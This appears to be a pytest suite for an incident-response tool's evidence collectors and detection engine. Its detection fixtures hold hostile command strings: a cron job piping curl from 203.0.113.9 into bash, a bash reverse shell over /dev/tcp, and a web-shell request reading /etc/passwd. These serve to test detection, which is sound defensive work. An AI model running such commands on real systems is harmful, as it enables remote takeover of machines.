"""The collector scripts, and that the platform can use what they write."""
import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

from app.collector import CollectorManager
from app.confidence_tiers import assign_tiers
from app.detection_engine import DetectionEngine

SCRIPTS = Path(__file__).resolve().parents[2] / "collectors"


def read(path) -> dict:
    return CollectorManager()._process_upload_sync(Path(path))["data"]


def findings(data) -> list[dict]:
    result = DetectionEngine().analyze(data)["findings"]
    assign_tiers(result, data)
    return result


def titles(data) -> dict:
    return {f["title"]: f for f in findings(data)}


# ── The scripts ──

def test_powershell_collector_is_plain_ascii():
    """Windows PowerShell 5.1 reads it in the local code page: one long dash
    in a string and the script does not start."""
    (SCRIPTS / "ir_collect.ps1").read_bytes().decode("ascii")


def test_shell_collector_needs_no_python():
    text = (SCRIPTS / "ir_collect.sh").read_text()
    code = "\n".join(l for l in text.splitlines() if not l.lstrip().startswith("#"))
    assert "python3 " not in code and text.startswith("#!/bin/sh")


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("sh"), reason="needs sh")
def test_shell_collector_from_start_to_finding(tmp_path):
    odd = tmp_path / 'we"ird na\\me'
    odd.mkdir()
    run = subprocess.run(["sh", str(SCRIPTS / "ir_collect.sh"), "--quick", "-o", str(odd)],
                         capture_output=True, text=True, timeout=300)
    assert run.returncode == 0, run.stdout + run.stderr
    [archive] = odd.iterdir()           # nothing but the archive is left behind
    assert archive.stat().st_mode & 0o077 == 0
    data = read(archive)
    assert data["system_info"][0]["hostname"]
    own = [p for p in data["processes"] if "ir_collect.sh" in p["cmdline"]]
    assert own and own[0]["path"].startswith("/") and own[0]["sha256"]
    assert any(u["name"] == "root" for u in data["users"])


@pytest.mark.skipif(sys.platform == "win32", reason="needs sh")
def test_shell_collector_refuses_a_missing_folder(tmp_path):
    run = subprocess.run(["sh", str(SCRIPTS / "ir_collect.sh"), "-o", str(tmp_path / "no")], capture_output=True)
    assert run.returncode == 2


@pytest.mark.skipif(not os.environ.get("IR_COLLECTIONS"), reason="only in CI, with archives of real computers")
def test_archives_of_real_computers():
    archives = [p for p in Path(os.environ["IR_COLLECTIONS"]).rglob("IR_*") if p.is_file()]
    assert archives
    for archive in archives:
        data = read(archive)
        assert "error" not in data, archive
        info = data["system_info"][0]
        limits = {l["artifact"]: l["reason"] for l in data.get("_parse_limits", [])}
        print(archive.name, info, {k: len(v) for k, v in data.items() if isinstance(v, list)}, limits, sep="\n")
        for f in findings(data):
            print(f["severity"], f["artifact"], f["title"], f["description"][:160], sep=" | ")
        assert len(data["processes"]) > 5 and data["installed_software"], archive
        if info["os"] == "Windows":
            assert len(data["services"]) > 50 and data["scheduled_tasks"] and data["autoruns"]
            assert all(len(data[k]) > 0 for k in ("evtx_System", "evtx_Security", "registry_SYSTEM"))
            assert any(p["sha256"] and p["signed_by"] for p in data["processes"])
        else:
            assert any(p["sha256"] for p in data["processes"])
            assert data["launch_items" if info["os"] == "Darwin" else "systemd_units"]


# ── The archive ──

def make_archive(path, files: dict) -> Path:
    with tarfile.open(path, "w:gz") as tf:
        for name, value in files.items():
            body = value if isinstance(value, bytes) else json.dumps(value).encode()
            member = tarfile.TarInfo(f"IR_host/{name}")
            member.size = len(body)
            tf.addfile(member, io.BytesIO(body))
    return path


def test_what_was_not_collected_is_in_the_coverage(tmp_path):
    data = read(make_archive(tmp_path / "a.tar.gz", {
        "users.json": [{"name": "root", "uid": "0"}],
        "collection_log.json": [{"artifact": "auth_log", "status": "error", "reason": "needs root"}]}))
    coverage = DetectionEngine().analyze(data)["coverage"]
    assert "collection_log" not in data and not coverage["complete"]
    assert coverage["not_scanned"] == [{"artifact": "auth_log", "reason": "collector: needs root"}]


def test_copied_file_gets_its_own_name_back():
    data = {"collected_files_manifest": [{"stored_as": "ab.bin", "original_path": "/tmp/x"}],
            "yara_matches": [{"rule": "r", "filename": "IR/files/ab.bin", "_source_file": "IR/files/ab.bin"}]}
    CollectorManager._read_collection_log(data)
    assert data["yara_matches"][0]["filename"] == "/tmp/x"


def test_broken_archive_is_an_error(tmp_path):
    (tmp_path / "a.tar.gz").write_bytes(b"not an archive")
    assert "could not be read" in read(tmp_path / "a.tar.gz")["error"]


# ── Linux and macOS detection ──

LINUX = {"system_info": [{"hostname": "h", "os": "Linux"}]}


@pytest.mark.parametrize("artifact, row, title", [
    ("cron_jobs", {"path": "/etc/cron.d/x", "command": "* * * * * root curl -s http://203.0.113.9/a | bash"},
     "Cron job: Downloaded script run directly"),
    ("systemd_units", {"name": "a.service", "path": "/etc/systemd/system/a.service", "command": "/tmp/.x/k"},
     "systemd unit starts a program from a temporary folder"),
    ("launch_items", {"name": "a", "path": "/Library/LaunchDaemons/a.plist", "signed_by": "unsigned",
                      "program": "/Users/a/b", "command": "/Users/a/b -x"}, "macOS launch item starts an unsigned program"),
    ("shell_profiles", {"path": "/etc/ld.so.preload", "command": "/lib/x.so"},
     "Library loaded into every program (ld.so.preload)"),
    ("shell_history", {"user": "a", "path": "/home/a/.bash_history", "command": "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"},
     "Command history: Reverse shell"),
    ("processes", {"pid": "2", "name": "k", "path": "/tmp/k (deleted)", "cmdline": "k"},
     "Program running from a temporary folder"),
    ("processes", {"pid": "2", "name": "k", "path": "/usr/bin/k", "cmdline": "[kworker/0:1]"},
     "Program pretends to be a kernel thread"),
    ("users", {"name": "svc", "uid": "0", "shell": "/bin/sh"}, "Second account with full (root) rights"),
    ("suid_files", {"path": "/usr/bin/bash", "mode": "-rwsr-xr-x"}, "SUID program that gives away its owner's rights"),
    ("changed_system_files", {"path": "/usr/sbin/sshd", "flags": "??5??????"}, "System program differs from its package"),
    ("wmi_subscriptions", {"name": "u", "command": "cmd /c a.exe"}, "WMI subscription runs a command"),
    ("protection_state", {"name": "Defender ExclusionPath", "value": "C:\\"},
     "Defender does not check a whole folder or file type"),
])
def test_attacks_are_found(artifact, row, title):
    assert title in titles({**LINUX, artifact: [row]})


@pytest.mark.parametrize("artifact, row", [
    ("shell_history", {"user": "a", "command": "curl http://localhost:8080/api | python3 -m json.tool"}),
    ("shell_history", {"user": "a", "command": "wget https://example.com/a.tar.gz && arp -a"}),
    ("suid_files", {"path": "/usr/bin/chsh", "mode": "-rwsr-xr-x"}),
    ("processes", {"pid": "2", "name": "kworker", "path": "", "cmdline": ""}),
    ("processes", {"pid": "2", "name": "a", "path": "/usr/bin/wget", "cmdline": "wget http://example.com"}),
    ("cron_jobs", {"path": "/etc/cron.daily/logrotate", "command": "/usr/sbin/logrotate /etc/logrotate.conf"}),
    ("recently_modified_files", {"path": "/home/a/mimikatz-notes.txt", "mode": "-rw-r--r--"}),
    ("wmi_subscriptions", {"name": "SCM Event Log Consumer", "command": "x"}),
])
def test_ordinary_things_are_left_alone(artifact, row):
    assert findings({**LINUX, artifact: [row]}) == []


def test_one_odd_file_name_does_not_hide_the_others():
    rows = [{"path": p, "mode": "-rwxr-xr-x"} for p in ("/tmp/a\\b", "/tmp/C:\\x", "/tmp/evil")]
    [hit] = findings({**LINUX, "recently_modified_files": rows})
    assert hit["title"] == "Program file in a temporary folder" and hit["occurrences"] == 3


def test_login_after_password_guessing():
    """Results of the text log parsers used to be thrown away."""
    failed = "2026-12-30T10:00:00+01:00 h sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2"
    login = failed.replace("Failed", "Accepted")
    found = titles({**LINUX, "auth_log": [{"raw": failed}] * 12 + [{"raw": login}]})
    hit = found["SSH login after many failed attempts"]
    assert hit["severity"] == "critical" and hit["evidence"]["timestamp"] == "2026-12-30T09:00:00Z"
    assert found["SSH password guessing from 203.0.113.9"]["evidence"]["attempt_count"] == 12
    # One typing mistake is not an attack.
    assert [f["severity"] for f in findings({**LINUX, "auth_log": [{"raw": failed}, {"raw": login}]})] == ["low", "low"]


def test_web_log_reports_what_was_answered_not_every_404():
    line = '203.0.113.9 - - [30/Dec/2026:10:00:00 +0000] "GET {} HTTP/1.1" {} 1'
    rows = [{"raw": line.format("/nothing", 404)}] * 50 + [{"raw": line.format("/shell.php?c=/etc/passwd", 200)}]
    assert [f["title"] for f in findings({**LINUX, "web_access_log": rows})] == ["Suspicious web request was answered"]


def test_report_names_the_examined_computer():
    from app.orchestrator import Orchestrator
    assert Orchestrator._hosts(LINUX) == ["h"] and Orchestrator._hosts({}) == []
